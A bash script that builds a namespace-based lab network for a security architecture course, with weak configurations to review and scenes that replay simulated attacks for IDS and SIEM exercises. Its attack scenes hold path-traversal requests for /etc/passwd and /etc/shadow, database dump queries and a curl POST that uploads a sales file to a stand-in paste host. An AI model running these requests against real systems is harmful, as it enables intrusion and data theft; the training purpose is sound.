#!/usr/bin/env bash
# sao-lab: the lab network for the escbash course
# "Security Architecture and Operations".
#
# Runs on: the learner's linux-devops-basic VM, as root. setup.sh installs it
# as /usr/local/sbin/sao-lab.
#
# It builds a small company network of Linux network namespaces INSIDE the
# VM. One namespace, rtr, is the router between six zones. The VM's own
# eth0, its default route, its firewall and its sshd on port 22 are never
# touched. The only change to the VM's own network is one extra card,
# sao-siem (10.66.43.50), that puts the VM itself in the management zone as
# the SIEM log collector, with a route for 10.66.40.0/21 only.
#
#   zone   router card  network          hosts (namespace = host name)
#   dmz    dmz0         10.66.40.0/24    proxy 10.66.40.10
#   app    app0         10.66.41.0/24    app 10.66.41.20   (reports app :8080)
#   data   data0        10.66.42.0/24    db 10.66.42.30    (lab database :5432)
#   mgmt   mgmt0        10.66.43.0/24    admin 10.66.43.10, siem 10.66.43.50 (the VM)
#   users  users0       10.66.44.0/24    staff 10.66.44.10, kiosk 10.66.44.30
#   out    out0         10.66.45.0/24    inet 10.66.45.80 + .81 (pkg/paste.example.test),
#                                        attacker 10.66.45.66
#   The router is 10.66.4X.1 in every zone. It starts with NO firewall.
#
# Usage:
#   sao-lab up              build the lab (keeps what is already there)
#   sao-lab down            remove the lab
#   sao-lab status          test the lab; exit 1 if something is broken
#   sao-lab scene <name>    zt, segmentation, proxy, ids, wifi, project-1, project-2
#   sao-lab replay-logs [project-2]
#                           send the lab hosts' syslog events to the SIEM at
#                           10.66.43.50 udp/514 (topic 04 and project 2)
#
# Everything in it (names, data, logs) is made up. Addresses outside the lab
# use RFC 5737 only in documents, names use RFC 2606 (.test).
set -euo pipefail

LIB=/opt/sao-lab
LOGDIR=/var/log/sao-lab
STATE=/var/lib/sao-lab
WORK=/root/sao
SIEM_IP=10.66.43.50
ZONES="dmz0:10.66.40.1 app0:10.66.41.1 data0:10.66.42.1 mgmt0:10.66.43.1 users0:10.66.44.1 out0:10.66.45.1"
HOSTS="proxy:dmz0:10.66.40.10 app:app0:10.66.41.20 db:data0:10.66.42.30 admin:mgmt0:10.66.43.10 staff:users0:10.66.44.10 kiosk:users0:10.66.44.30 inet:out0:10.66.45.80 attacker:out0:10.66.45.66"
IP=$(command -v ip)
PY=$(command -v python3)

die() { echo "sao-lab: $*" >&2; exit 1; }
say() { echo "==> $*"; }
[ "$(id -u)" = 0 ] || die "run me as root"

# ---------------------------------------------------------------- files

write_files() {
  install -d -m 755 "$LIB" "$LOGDIR" "$STATE" "$WORK"
  cat > "$LIB/svc.py" <<'PY'
#!/usr/bin/env python3
"""Small services for the escbash Security Architecture and Operations lab.
All data is made up. Modes: reports, db, inet, web, listen PORT..."""
import http.server, os, socket, socketserver, sys, threading, time

LOGDIR = "/var/log/sao-lab"


def now():
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.localtime())


def log(path, line):
    with open(path, "a") as f:
        f.write(f"{now()} {line}\n")


class Quiet(http.server.BaseHTTPRequestHandler):
    server_version = "lab"
    sys_version = ""

    def log_message(self, fmt, *args):
        pass

    def reply(self, code, body):
        data = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(data)


class Reports(Quiet):
    """The reports app. Reads /srv/reports/data, logs to /srv/reports/access.log."""

    def handle_any(self):
        path = self.path.split("?")[0]
        try:
            with open("/srv/reports/data/q4-sales.csv") as f:
                rows = sum(1 for _ in f) - 1
            if path == "/health":
                code, body = 200, "ok\n"
            elif path in ("/", "/reports", "/reports/"):
                code, body = 200, f"reports-app: Q4 sales report, {rows} rows\n"
            elif path.startswith("/admin"):
                code, body = 200, "reports-app: admin console\n"
            else:
                code, body = 404, "reports-app: not found\n"
            log("/srv/reports/access.log",
                f"{self.client_address[0]} {self.command} {self.path} {code} "
                f"xff={self.headers.get('X-Forwarded-For', '-')} "
                f"client_dn={self.headers.get('X-Client-DN', '-')}")
        except OSError as e:
            code, body = 500, f"reports-app: cannot read or write /srv/reports ({e.strerror})\n"
        self.reply(code, body)

    do_GET = do_POST = do_HEAD = handle_any


class Inet(Quiet):
    """Two made-up internet sites on one server, chosen by the Host header."""

    def handle_any(self):
        host = (self.headers.get("Host") or "-").split(":")[0]
        n = int(self.headers.get("Content-Length") or 0)
        if n:
            self.rfile.read(min(n, 1 << 20))
        if host == "pkg.example.test":
            code, body = 200, "pkg.example.test: package index for noble\n"
        elif host == "paste.example.test":
            code, body = 200, "paste.example.test: paste stored\n"
        else:
            code, body = 404, "unknown site\n"
        log(f"{LOGDIR}/inet.log", f"{self.client_address[0]} {host} {self.command} {self.path} {code}")
        self.reply(code, body)

    do_GET = do_POST = do_HEAD = handle_any


class Web(Quiet):
    """A plain shop front page, used while the lab records traffic."""

    def handle_any(self):
        path = self.path.split("?")[0]
        if path in ("/", "/reports/", "/static/app.css"):
            self.reply(200, "kestrel books\n")
        else:
            self.reply(404, "not found\n")

    do_GET = do_POST = do_HEAD = handle_any


class TS(socketserver.ThreadingMixIn, socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True


class HS(http.server.ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True


def db():
    class H(socketserver.BaseRequestHandler):
        def handle(self):
            self.request.settimeout(2)
            try:
                data = self.request.recv(300)
            except OSError:
                data = b""
            text = data.decode("ascii", "replace").strip().replace("\n", " ")
            log(f"{LOGDIR}/db.log", f"{self.client_address[0]} {text or '-'}")
            try:
                self.request.sendall(b"FATAL:  lab database, no real data here\n")
            except OSError:
                pass
    TS(("0.0.0.0", 5432), H).serve_forever()


def listen(ports):
    class H(socketserver.BaseRequestHandler):
        def handle(self):
            try:
                self.request.sendall(b"lab listener\n")
            except OSError:
                pass
    for p in ports[1:]:
        threading.Thread(target=TS(("0.0.0.0", int(p)), H).serve_forever, daemon=True).start()
    TS(("0.0.0.0", int(ports[0])), H).serve_forever()


mode = sys.argv[1]
if mode == "reports":
    HS(("0.0.0.0", 8080), Reports).serve_forever()
elif mode == "inet":
    HS(("0.0.0.0", 80), Inet).serve_forever()
elif mode == "web":
    HS(("0.0.0.0", int(sys.argv[2]) if len(sys.argv) > 2 else 80), Web).serve_forever()
elif mode == "db":
    db()
elif mode == "listen":
    listen(sys.argv[2:])
else:
    sys.exit("unknown mode")
PY
  chmod 755 "$LIB/svc.py"

  # The reports app and its data. root-owned on purpose: topic 01 moves the
  # app to its own service user.
  install -d -m 750 /srv/reports /srv/reports/data
  if [ ! -s /srv/reports/data/q4-sales.csv ]; then
    cat > /srv/reports/data/q4-sales.csv <<'EOF'
region,month,orders,total_eur
north,2026-10,1180,48210.40
north,2026-11,1322,53977.15
north,2026-12,1405,59012.90
south,2026-10,902,36110.00
south,2026-11,977,40125.75
south,2026-12,1101,45980.30
west,2026-10,640,25110.80
west,2026-11,701,27954.60
west,2026-12,812,33401.25
EOF
    chmod 640 /srv/reports/data/q4-sales.csv
  fi
  touch /srv/reports/access.log

  cat > /etc/systemd/system/sao-reports.service <<EOF
[Unit]
Description=reports app of the escbash SAO lab (namespace app, port 8080)
After=network.target

[Service]
NetworkNamespacePath=/run/netns/app
ExecStart=$PY $LIB/svc.py reports
Restart=on-failure
RestartSec=1

[Install]
WantedBy=multi-user.target
EOF
  systemctl daemon-reload
}

hosts_file() {
  local tmp
  tmp=$(mktemp)
  sed '/# sao-lab begin/,/# sao-lab end/d' /etc/hosts > "$tmp"
  cat >> "$tmp" <<'EOF'
# sao-lab begin (escbash lab names, all inside this VM)
10.66.40.10 proxy.sao.test reports.sao.test
10.66.41.20 app.sao.test
10.66.42.30 db.sao.test
10.66.43.10 admin.sao.test
10.66.43.50 siem.sao.test
10.66.44.10 staff.sao.test
10.66.44.30 kiosk.sao.test
10.66.45.80 pkg.example.test
10.66.45.81 paste.example.test
# sao-lab end
EOF
  cat "$tmp" > /etc/hosts
  rm -f "$tmp"
}

# ---------------------------------------------------------------- network

ns_exists() { [ -e "/run/netns/$1" ]; }

ns_base() {
  ns_exists "$1" || $IP netns add "$1"
  $IP -n "$1" link set lo up
  ip netns exec "$1" sysctl -qw net.ipv6.conf.all.disable_ipv6=1 >/dev/null 2>&1 || true
}

net_up() {
  ns_base rtr
  ip netns exec rtr sysctl -qw net.ipv4.ip_forward=1
  local z br gw h name zone addr
  for z in $ZONES; do
    br=${z%%:*}; gw=${z##*:}
    $IP -n rtr link show "$br" >/dev/null 2>&1 || $IP -n rtr link add "$br" type bridge
    $IP -n rtr addr show dev "$br" | grep -q "inet $gw/" || $IP -n rtr addr add "$gw/24" dev "$br"
    $IP -n rtr link set "$br" up
  done
  for h in $HOSTS; do
    name=${h%%:*}; zone=$(echo "$h" | cut -d: -f2); addr=${h##*:}
    gw="${addr%.*}.1"
    ns_base "$name"
    if ! $IP -n "$name" link show eth0 >/dev/null 2>&1; then
      $IP link del "t-$name" >/dev/null 2>&1 || true
      $IP -n rtr link del "v-$name" >/dev/null 2>&1 || true
      $IP link add "v-$name" type veth peer name "t-$name"
      $IP link set "v-$name" netns rtr
      $IP link set "t-$name" netns "$name"
      $IP -n "$name" link set "t-$name" name eth0
    fi
    $IP -n rtr link set "v-$name" master "$zone" up
    $IP -n "$name" addr show dev eth0 | grep -q "inet $addr/" || $IP -n "$name" addr add "$addr/24" dev eth0
    $IP -n "$name" link set eth0 up
    $IP -n "$name" route replace default via "$gw"
  done
  $IP -n inet addr show dev eth0 | grep -q 'inet 10.66.45.81/' || $IP -n inet addr add 10.66.45.81/24 dev eth0
  # The VM itself joins the management zone as the SIEM collector.
  if ! $IP link show sao-siem >/dev/null 2>&1; then
    $IP -n rtr link del v-siem >/dev/null 2>&1 || true
    $IP link add sao-siem type veth peer name t-siem
    $IP link set t-siem netns rtr
    $IP -n rtr link set t-siem name v-siem
  fi
  $IP -n rtr link set v-siem master mgmt0 up
  $IP addr show dev sao-siem | grep -q "inet $SIEM_IP/" || $IP addr add "$SIEM_IP/24" dev sao-siem
  $IP link set sao-siem up
  $IP route replace 10.66.40.0/21 via 10.66.43.1 dev sao-siem
}

unit_up() {  # unit_up <unit> <namespace> <args...>
  local unit=$1 ns=$2
  shift 2
  systemctl is-active --quiet "$unit" && return 0
  systemctl reset-failed "$unit" >/dev/null 2>&1 || true
  systemd-run --quiet --collect --unit="$unit" "$IP" netns exec "$ns" "$PY" "$LIB/svc.py" "$@"
}

wait_port() {  # wait_port <namespace> <port>
  local i
  for i in $(seq 1 40); do
    ip netns exec "$1" ss -Htln "sport = :$2" | grep -q . && return 0
    sleep 0.25
  done
  die "nothing listens on port $2 in namespace $1"
}

services_up() {
  systemctl enable sao-reports.service >/dev/null 2>&1 || true
  systemctl is-active --quiet sao-reports.service || systemctl restart sao-reports.service
  unit_up escbash-sao-db db db
  unit_up escbash-sao-inet inet inet
  wait_port app 8080
  wait_port db 5432
  wait_port inet 80
}

listeners_up() {  # stand-in services, so every planned flow has something to answer
  unit_up escbash-sao-listen-proxy proxy listen 443 3128
  unit_up escbash-sao-listen-app app listen 22
  unit_up escbash-sao-listen-db db listen 22
  unit_up escbash-sao-listen-admin admin listen 22
  unit_up escbash-sao-listen-inet inet listen 443
  wait_port proxy 443; wait_port proxy 3128; wait_port app 22
  wait_port db 22; wait_port admin 22; wait_port inet 443
}

up() {
  write_files
  hosts_file
  net_up
  services_up
  say "Lab network up: 8 hosts in 6 zones behind router rtr, the VM is siem 10.66.43.50"
}

down() {
  local u n
  for u in $(systemctl list-units --plain --no-legend 'escbash-sao-*' 2>/dev/null | awk '{print $1}'); do
    systemctl stop "$u" >/dev/null 2>&1 || true
  done
  systemctl stop sao-reports.service >/dev/null 2>&1 || true
  for n in rtr proxy app db admin staff kiosk inet attacker; do
    ns_exists "$n" && $IP netns del "$n"
  done
  $IP link del sao-siem >/dev/null 2>&1 || true
  sed -i '/# sao-lab begin/,/# sao-lab end/d' /etc/hosts
  say "Lab network removed"
}

status() {
  local bad=0 h name addr
  for h in $HOSTS; do
    name=${h%%:*}; addr=${h##*:}
    if ns_exists "$name" && ip netns exec "$name" ping -c 1 -W 1 "${addr%.*}.1" >/dev/null 2>&1; then
      echo "ok    $name $addr"
    else
      echo "FAIL  $name $addr cannot reach its router"; bad=1
    fi
  done
  if ping -c 1 -W 1 10.66.43.1 >/dev/null 2>&1; then echo "ok    siem $SIEM_IP (this VM)"; else echo "FAIL  siem $SIEM_IP"; bad=1; fi
  for s in app:8080 db:5432 inet:80; do
    if ip netns exec "${s%%:*}" ss -Htln "sport = :${s##*:}" | grep -q .; then
      echo "ok    ${s%%:*} listens on ${s##*:}"
    else
      echo "FAIL  ${s%%:*} does not listen on ${s##*:}"; bad=1
    fi
  done
  return $bad
}

# ---------------------------------------------------------------- scenes

scene_zt() {
  install -d "$WORK/zt"
  say "Scene zt: the reports app runs as root on 10.66.41.20:8080, open to every zone"
}

scene_segmentation() {
  listeners_up
  install -d "$WORK/segmentation"
  cat > "$WORK/segmentation/flow-requests.csv" <<'EOF'
id,requested_by,from_host,to_host,to_ip,proto,port,reason
FR-01,web team,staff,proxy,10.66.40.10,tcp,443,staff open the reports site
FR-02,web team,proxy,app,10.66.41.20,tcp,8080,the reverse proxy forwards requests to the app
FR-03,app team,app,db,10.66.42.30,tcp,5432,the app reads the sales tables
FR-04,analysts,staff,db,10.66.42.30,tcp,5432,run SQL by hand because it is faster than the reports
FR-05,ops team,admin,app,10.66.41.20,tcp,22,SSH for deployments
FR-06,ops team,admin,db,10.66.42.30,tcp,22,SSH for database patching
FR-07,app team,app,inet,10.66.45.80,tcp,80,download packages straight from the internet
FR-08,app team,app,proxy,10.66.40.10,tcp,3128,download packages through the egress proxy
FR-09,partner team,inet,app,10.66.41.20,tcp,8080,partner webhook straight to the app
FR-10,security,app,siem,10.66.43.50,udp,514,send app logs to the SIEM
FR-11,security,db,siem,10.66.43.50,udp,514,send database logs to the SIEM
FR-12,security,proxy,siem,10.66.43.50,udp,514,send proxy logs to the SIEM
FR-13,kiosk vendor,kiosk,admin,10.66.43.10,tcp,22,remote support for the kiosk from the admin host
FR-14,web team,inet,proxy,10.66.40.10,tcp,443,customers on the internet open the shop
FR-15,db team,db,inet,10.66.45.80,tcp,443,nightly backup straight to a cloud bucket
FR-16,web team,proxy,inet,10.66.45.80,tcp,80,the egress proxy fetches packages for the app
EOF
  cat > "$WORK/segmentation/assets.csv" <<'EOF'
host,ip,zone,role,data
proxy,10.66.40.10,dmz,reverse proxy and egress proxy,none
app,10.66.41.20,app,reports app,reads customer orders
db,10.66.42.30,data,sales database,customer orders (confidential)
admin,10.66.43.10,mgmt,admin jump host,SSH keys of the ops team
siem,10.66.43.50,mgmt,log collector,all logs
staff,10.66.44.10,users,employee laptop,none
kiosk,10.66.44.30,users,shared shop-floor kiosk,none
inet,10.66.45.80,out,the internet (pkg.example.test),none
EOF
  say "Scene segmentation: flow requests in $WORK/segmentation, stand-in listeners on every planned port"
}

# A made-up key in WireGuard's format (base64 of 32 bytes), not a real key.
wg_key() { "$PY" -c 'import base64, hashlib, sys; print(base64.b64encode(hashlib.sha256(sys.argv[1].encode()).digest()).decode())' "$1"; }

scene_proxy() {
  install -d "$WORK/vpn" "$WORK/proxy"
  cat > "$WORK/vpn/wg0.conf" <<EOF
# wg0 on vpn-gw-01: remote access for the ops team into the mgmt zone.
# Owner: ops team. Last review: 2026-06-02. Example keys, not real ones.
[Interface]
Address = 10.66.46.1/24
ListenPort = 51820
PrivateKey = $(wg_key sao-hub-private)

# peer: m.lee laptop
[Peer]
PublicKey = $(wg_key sao-peer-mlee)
AllowedIPs = 0.0.0.0/0

# peer: a.novak laptop
[Peer]
PublicKey = $(wg_key sao-peer-anovak)
AllowedIPs = 10.66.46.11/32

# peer: r.okafor laptop (contractor, contract ended 2026-11-30)
[Peer]
PublicKey = $(wg_key sao-peer-rokafor)
AllowedIPs = 10.66.46.13/32

# peer: build server
[Peer]
PublicKey = $(wg_key sao-peer-build)
AllowedIPs = 10.66.0.0/16
EOF
  chmod 644 "$WORK/vpn/wg0.conf"
  cat > "$WORK/vpn/peers.csv" <<EOF
name,owner,tunnel_ip,public_key,status
m.lee laptop,m.lee,10.66.46.12,$(wg_key sao-peer-mlee),active
a.novak laptop,a.novak,10.66.46.11,$(wg_key sao-peer-anovak),active
r.okafor laptop,r.okafor,10.66.46.13,$(wg_key sao-peer-rokafor),left 2026-11-30
build server,ops team,10.66.46.20,$(wg_key sao-peer-build),active
EOF
  say "Scene proxy: $WORK/vpn/wg0.conf to review; tinyproxy installed but not running"
}

record_start() {  # record_start <iface> <file>
  rm -f "$2"
  ip netns exec rtr tcpdump -i "$1" -U -s 0 -w "$2" ip >/dev/null 2>&1 &
  echo $! >> "$STATE/tcpdump.pids"
}

record_stop() {
  sleep 1
  if [ -s "$STATE/tcpdump.pids" ]; then
    kill $(cat "$STATE/tcpdump.pids") 2>/dev/null || true
  fi
  rm -f "$STATE/tcpdump.pids"
  sleep 1
}

req() {  # req <namespace> <user agent> <url> [extra curl args]
  local ns=$1 ua=$2 url=$3
  shift 3
  ip netns exec "$ns" curl -s -o /dev/null --max-time 4 --path-as-is -A "$ua" "$@" "$url" || true
  sleep 0.2
}

dbsend() {  # dbsend <namespace> <text>
  printf '%s\n' "$2" | ip netns exec "$1" nc -N -w 2 10.66.42.30 5432 >/dev/null 2>&1 || true
  sleep 0.2
}

scene_ids() {
  install -d "$WORK/ids/pcap"
  unit_up escbash-sao-rec-web proxy web 80
  wait_port proxy 80
  rm -f "$STATE/tcpdump.pids"
  record_start out0 "$WORK/ids/pcap/edge.pcap"
  record_start data0 "$WORK/ids/pcap/data.pcap"
  sleep 2
  local ff="Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"
  req inet "$ff" http://10.66.40.10/
  req inet "$ff" http://10.66.40.10/reports/
  req inet "$ff" http://10.66.40.10/static/app.css
  dbsend app "SELECT region, total_eur FROM q4_sales;"
  req attacker "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)" http://10.66.40.10/.env
  req attacker "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000002)" http://10.66.40.10/backup.zip
  req attacker "curl/8.5.0" "http://10.66.40.10/download?file=../../../../etc/passwd"
  req attacker "curl/8.5.0" "http://10.66.40.10/download?file=..%2f..%2f..%2fetc%2fshadow"
  ip netns exec attacker nc -z -w 2 10.66.42.30 5432 >/dev/null 2>&1 || true
  dbsend app "SELECT count(*) FROM orders;"
  dbsend kiosk "COPY customers TO STDOUT;"
  dbsend kiosk "COPY orders TO STDOUT;"
  req inet "$ff" http://10.66.40.10/reports/
  dbsend app "SELECT region, total_eur FROM q4_sales;"
  record_stop
  systemctl stop escbash-sao-rec-web >/dev/null 2>&1 || true
  [ -s "$WORK/ids/pcap/edge.pcap" ] && [ -s "$WORK/ids/pcap/data.pcap" ] || die "the captures are empty"
  say "Scene ids: $WORK/ids/pcap/edge.pcap ($(stat -c %s "$WORK/ids/pcap/edge.pcap") bytes) and data.pcap ($(stat -c %s "$WORK/ids/pcap/data.pcap") bytes)"
}

scene_wifi() {
  install -d "$WORK/wifi"
  cat > "$WORK/wifi/hostapd-office.conf" <<'EOF'
# hostapd config for the office access points (AP-1 to AP-3).
# Copied from the 2019 install. Owner: it team.
interface=wlan0
driver=nl80211
ssid=Kestrel-Office
country_code=DE
hw_mode=g
channel=6
ignore_broadcast_ssid=1
macaddr_acl=1
accept_mac_file=/etc/hostapd/office.accept
auth_algs=1
wpa=1
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
wpa_passphrase=kestrel2019
wps_state=2
eap_server=1
ap_pin=12345670
EOF
  chmod 644 "$WORK/wifi/hostapd-office.conf"
  printf 'printers-on-vlan-30-only\n' > "$WORK/wifi/iot-passphrase.txt"
  chmod 600 "$WORK/wifi/iot-passphrase.txt"
  cat > "$WORK/wifi/ap-inventory.csv" <<'EOF'
bssid,ssid,channel,security,location
00:00:5e:00:53:10,Kestrel-Office,1,WPA3-SAE,floor 1
00:00:5e:00:53:11,Kestrel-Office,6,WPA3-SAE,floor 2
00:00:5e:00:53:12,Kestrel-Office,11,WPA3-SAE,warehouse
00:00:5e:00:53:20,Kestrel-IoT,6,WPA2-PSK,floor 1
00:00:5e:00:53:30,Kestrel-Guest,1,OWE,lobby
EOF
  cat > "$WORK/wifi/survey-2026-12-20.csv" <<'EOF'
time,bssid,ssid,channel,security,signal_dbm,where
09:02,00:00:5e:00:53:10,Kestrel-Office,1,WPA3-SAE,-48,floor 1
09:03,00:00:5e:00:53:20,Kestrel-IoT,6,WPA2-PSK,-55,floor 1
09:04,00:00:5e:00:53:a1,CafeCorner,11,WPA2-PSK,-81,floor 1
09:10,00:00:5e:00:53:11,Kestrel-Office,6,WPA2-PSK,-51,floor 2
09:12,00:00:5e:00:53:a2,Flat-4B,1,WPA2-PSK,-84,floor 2
09:13,00:00:5e:00:53:77,PrinterSetup-77,6,OPEN,-44,floor 2
09:21,00:00:5e:00:53:12,Kestrel-Office,11,WPA3-SAE,-50,warehouse
09:30,00:00:5e:00:53:30,Kestrel-Guest,1,OWE,-46,lobby
09:31,00:00:5e:00:53:66,Kestrel-Office,6,WPA2-PSK,-39,lobby
09:32,00:00:5e:00:53:a1,CafeCorner,11,WPA2-PSK,-70,lobby
09:33,00:00:5e:00:53:66,Kestrel-Office,6,WPA2-PSK,-37,lobby
EOF
  cat > "$WORK/wifi/switch-mac-table.txt" <<'EOF'
switch sw-floor2, mac address table, 2026-12-20 09:40
port    vlan  mac                 note
Gi0/1   10    00:00:5e:00:53:11   AP-2 uplink
Gi0/2   10    00:00:5e:00:53:c4   staff desk 2-04
Gi0/3   10    00:00:5e:00:53:c5   staff desk 2-05
Gi0/9   30    00:00:5e:00:53:d1   printer 2-north
Gi0/14  10    00:00:5e:00:53:77
Gi0/24  1     00:00:5e:00:53:01   uplink to core
EOF
  say "Scene wifi: access point configs and the survey are in $WORK/wifi"
}

# The router firewall of the projects: the approved flow matrix of topic 02.
project_router() {  # project_router <file> <extra rules...>
  local f=$1
  shift
  cat > "$f" <<'EOF'
# Router policy for the reports platform: the approved flow matrix.
# Load with: ip netns exec rtr nft -f <this file>
define DMZ = "dmz0"
define APP = "app0"
define DATA = "data0"
define MGMT = "mgmt0"
define USERS = "users0"
define OUT = "out0"
define PROXY = 10.66.40.10
define APPHOST = 10.66.41.20
define DB = 10.66.42.30
define ADMIN = 10.66.43.10
define SIEM = 10.66.43.50
define PKG = 10.66.45.80

table inet sao_zones
delete table inet sao_zones

table inet sao_zones {
    chain forward {
        type filter hook forward priority 0; policy drop;
        ct state established,related accept
        ct state invalid drop
        iifname { $USERS, $OUT } ip daddr $PROXY tcp dport { 80, 443 } accept comment "FR-01 FR-14 front door"
        ip saddr $PROXY ip daddr $APPHOST tcp dport 8080 accept comment "FR-02"
        ip saddr $APPHOST ip daddr $DB tcp dport 5432 accept comment "FR-03"
        ip saddr $ADMIN tcp dport 22 accept comment "FR-05 FR-06 admin SSH"
        ip saddr $APPHOST ip daddr $PROXY tcp dport 3128 accept comment "FR-08 egress proxy"
        ip saddr $PROXY oifname $OUT tcp dport { 80, 443 } accept comment "FR-16 proxy egress"
        oifname $MGMT ip daddr $SIEM udp dport 514 accept comment "FR-10 FR-11 FR-12 logs"
        iifname $USERS oifname $OUT tcp dport { 80, 443 } accept comment "staff web browsing"
EOF
  local r
  for r in "$@"; do printf '        %s\n' "$r" >> "$f"; done
  cat >> "$f" <<'EOF'
        counter drop comment "everything else"
    }
}
EOF
}

scene_project_1() {
  listeners_up
  systemctl stop escbash-sao-listen-proxy >/dev/null 2>&1 || true   # the learner's proxies use 443 and 3128
  install -d "$WORK/project1"
  project_router "$WORK/project1/router.nft"
  ip netns exec rtr nft -f "$WORK/project1/router.nft"
  cat > "$WORK/project1/approved-flows.csv" <<'EOF'
src_host,dst_host,dst_ip,proto,port,request
staff,proxy,10.66.40.10,tcp,443,FR-01
staff,proxy,10.66.40.10,tcp,80,FR-01
inet,proxy,10.66.40.10,tcp,443,FR-14
proxy,app,10.66.41.20,tcp,8080,FR-02
app,db,10.66.42.30,tcp,5432,FR-03
admin,app,10.66.41.20,tcp,22,FR-05
admin,db,10.66.42.30,tcp,22,FR-06
app,proxy,10.66.40.10,tcp,3128,FR-08
proxy,inet,10.66.45.80,tcp,80,FR-16
app,siem,10.66.43.50,udp,514,FR-10
db,siem,10.66.43.50,udp,514,FR-11
proxy,siem,10.66.43.50,udp,514,FR-12
EOF
  say "Scene project-1: the router enforces $WORK/project1/router.nft; the front door is yours to build"
}

scene_project_2() {
  install -d "$WORK/project2/pcap"
  listeners_up
  systemctl stop escbash-sao-listen-proxy >/dev/null 2>&1 || true
  unit_up escbash-sao-front proxy web 80
  wait_port proxy 80
  project_router "$WORK/project2/router.nft" \
    'iifname $USERS ip daddr $APPHOST tcp dport 8080 accept comment "TEMP-1182 load test from the users zone, expires 2026-12-01"'
  ip netns exec rtr nft -f "$WORK/project2/router.nft"
  rm -f "$STATE/tcpdump.pids"
  record_start out0 "$WORK/project2/pcap/edge.pcap"
  record_start app0 "$WORK/project2/pcap/core.pcap"
  sleep 2
  local ff="Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"
  req inet "$ff" http://10.66.40.10/
  req staff "$ff" http://10.66.40.10/reports/
  ip netns exec proxy curl -s -o /dev/null --max-time 4 -H 'X-Forwarded-For: 10.66.44.10' http://10.66.41.20:8080/reports/ || true
  local i
  for i in 1 2 3 4 5 6; do
    req attacker "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:00000$i)" "http://10.66.40.10/test-$i.php"
  done
  req kiosk "curl/8.5.0" http://10.66.41.20:8080/reports/
  req kiosk "curl/8.5.0" "http://10.66.41.20:8080/admin/export?table=customers"
  req kiosk "curl/8.5.0" http://paste.example.test/upload -X POST --data-binary @/srv/reports/data/q4-sales.csv
  req inet "$ff" http://10.66.40.10/reports/
  record_stop
  [ -s "$WORK/project2/pcap/edge.pcap" ] && [ -s "$WORK/project2/pcap/core.pcap" ] || die "the captures are empty"
  say "Scene project-2: captures in $WORK/project2/pcap, router policy in $WORK/project2/router.nft"
}

# ---------------------------------------------------------------- syslog replay

slog() {  # slog <namespace> <tag> <message>
  ip netns exec "$1" logger -d -n "$SIEM_IP" -P 514 -t "$2" "$3"
  sleep 0.05
}

replay_logs() {
  local which=${1:-topic}
  if [ "$which" = project-2 ]; then
    slog proxy sao-proxy 'front door: 10.66.45.66 GET /test-1.php 404 ua=Nikto'
    slog proxy sao-proxy 'front door: 10.66.45.66 GET /test-2.php 404 ua=Nikto'
    slog proxy sao-proxy 'front door: 10.66.44.10 GET /reports/ 200'
    slog app sao-app 'request from 10.66.40.10 GET /reports/ 200 xff=10.66.44.10'
    slog app sao-app 'request from 10.66.44.30 GET /reports/ 200 xff=-'
    slog app sao-app 'request from 10.66.44.30 GET /admin/export?table=customers 200 xff=- bytes=48213'
    slog db sao-db 'query from 10.66.41.20 user=app: COPY customers TO STDOUT (export job)'
    slog kiosk sao-kiosk 'sudo: kiosk : COMMAND=/usr/bin/curl -X POST http://paste.example.test/upload'
    slog proxy sao-proxy 'front door: 10.66.45.80 GET /reports/ 200'
  else
    slog app sao-app 'request from 10.66.40.10 GET /reports/ 200 xff=10.66.44.10'
    slog db sao-db 'auth ok user=app from 10.66.41.20'
    local i
    for i in 1 2 3 4 5 6; do slog db sao-db 'auth failed user=reporting from 10.66.44.30'; done
    slog db sao-db 'auth failed user=admin from 10.66.45.66'
    slog db sao-db 'auth failed user=admin from 10.66.45.66'
    slog db sao-db 'auth ok user=reporting from 10.66.44.30'
    slog proxy sao-proxy 'front door: 10.66.45.66 GET /.env 404 ua=Nikto'
    slog db sao-db 'auth ok user=app from 10.66.41.20'
    slog kiosk sao-kiosk 'session opened for user kiosk'
    slog app sao-app 'request from 10.66.40.10 GET /reports/ 200 xff=10.66.44.10'
  fi
  say "Sent the lab hosts' syslog events to $SIEM_IP udp/514"
}

case "${1:-}" in
  up) up ;;
  down) down ;;
  status) status ;;
  scene)
    up
    case "${2:-}" in
      zt) scene_zt ;;
      segmentation) scene_segmentation ;;
      proxy) scene_proxy ;;
      ids) scene_ids ;;
      wifi) scene_wifi ;;
      project-1) scene_project_1 ;;
      project-2) scene_project_2 ;;
      *) die "unknown scene '${2:-}'" ;;
    esac ;;
  replay-logs) replay_logs "${2:-topic}" ;;
  *) sed -n '2,32p' "$0"; exit 2 ;;
esac
